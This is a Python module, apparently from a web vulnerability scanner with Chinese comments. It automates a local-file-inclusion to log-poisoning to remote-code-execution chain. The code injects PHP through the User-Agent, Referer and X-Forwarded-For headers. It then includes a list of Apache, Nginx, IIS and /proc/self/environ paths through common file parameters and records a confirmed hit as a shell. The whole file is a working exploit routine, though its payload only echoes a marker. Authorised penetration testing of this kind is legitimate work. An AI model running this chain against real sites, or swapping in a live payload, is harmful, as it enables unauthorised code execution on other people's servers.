"""
LFI → 日志投毒 → RCE 链（v13）
Author: 火柴 | GitHub: huocai250

前提：已有可读文件的 LFI 注入点（本模块自己也会找）。
链路：
  1) 把 PHP 代码塞进 User-Agent 写入 Web 访问日志；
  2) 用 LFI 包含日志文件（Apache/Nginx/IIS 常见路径 + /proc/self/environ）；
  3) 响应里出现代码执行结果（不含 <?php 原文）即 RCE 成立。
"""
from core.scanner import BaseScanner
from core.colors import log
from utils.http import build_url

MARK = "wvslpg"
CODE = f"<?php echo '{MARK}'; ?>"
LOG_PATHS = [
    "/var/log/apache2/access.log",
    "/var/log/httpd/access_log",
    "/var/log/nginx/access.log",
    "/var/log/nginx/error.log",
    "/usr/local/apache2/logs/access_log",
    "/var/log/apache/access.log",
    "/proc/self/environ",
    "C:/xampp/apache/logs/access.log",
    "C:/inetpub/logs/LogFiles/",
]
FILE_PARAMS = ["file", "page", "path", "doc", "template", "include", "view",
               "load", "read", "filename", "url"]


class LogPoisonScanner(BaseScanner):
    name = "logpoison"
    passive = False

    def run(self):
        points = self._points()
        if not points:
            log("INFO", "日志投毒：未发现疑似文件包含参数，跳过")
            return

        # 1) 投毒：把 PHP 代码写进访问日志
        for header in ("User-Agent", "Referer", "X-Forwarded-For"):
            self.get(self.target, headers={header: CODE})
        log("INFO", f"已向访问日志写入投毒标记（{len(points)} 个候选参数）")

        # 2) 包含日志文件
        for (url, method, params, pname) in points:
            for log_path in LOG_PATHS:
                test = dict(params)
                test[pname] = log_path
                if method == "POST":
                    r = self.post(url, data=test)
                else:
                    r = self.get(build_url(url, test))
                if r is None or r.status_code != 200:
                    continue
                text = r.text or ""
                if MARK not in text:
                    continue
                if "<?php" in text:
                    self.add("日志投毒", "HIGH",
                             f"LFI 可读投毒后的日志文件: {pname}={log_path}"
                             "（日志内容可读，但未按 PHP 解析）",
                             evidence=text[max(0, text.find(MARK) - 40):][:300],
                             url=build_url(url, test), confidence="疑似",
                             tag=f"logpoison:read:{log_path}")
                    self.ctx.store.add_file(build_url(url, test), log_path, text[:400])
                    break
                self.add("日志投毒", "CRITICAL",
                         f"LFI + 日志投毒 RCE 成立: {pname}={log_path} 执行了注入代码",
                         evidence=f"响应含执行结果 {MARK}，不含 <?php 原文\n"
                                  f"{text[max(0, text.find(MARK) - 40):][:300]}",
                         url=build_url(url, test), confidence="确认",
                         tag=f"logpoison:rce:{log_path}")
                self.ctx.store.add_shell(build_url(url, test), "logpoison-rce",
                                         note=log_path)
                log("VULN", f"日志投毒 RCE: {pname} → {log_path}")
                return

    def _points(self):
        out = []
        for p in list(self.ctx.injection_points):
            name = (p.get("param") or "").lower()
            if name in FILE_PARAMS or not name:
                out.append((p.get("url") or self.target, p.get("method", "GET"),
                            dict(p.get("params") or {}), p.get("param") or "file"))
        if not out:
            # 回退：直接对种子 URL 试常见参数名
            for name in FILE_PARAMS[:6]:
                out.append((self.target, "GET", {name: "index"}, name))
        return out[:6]
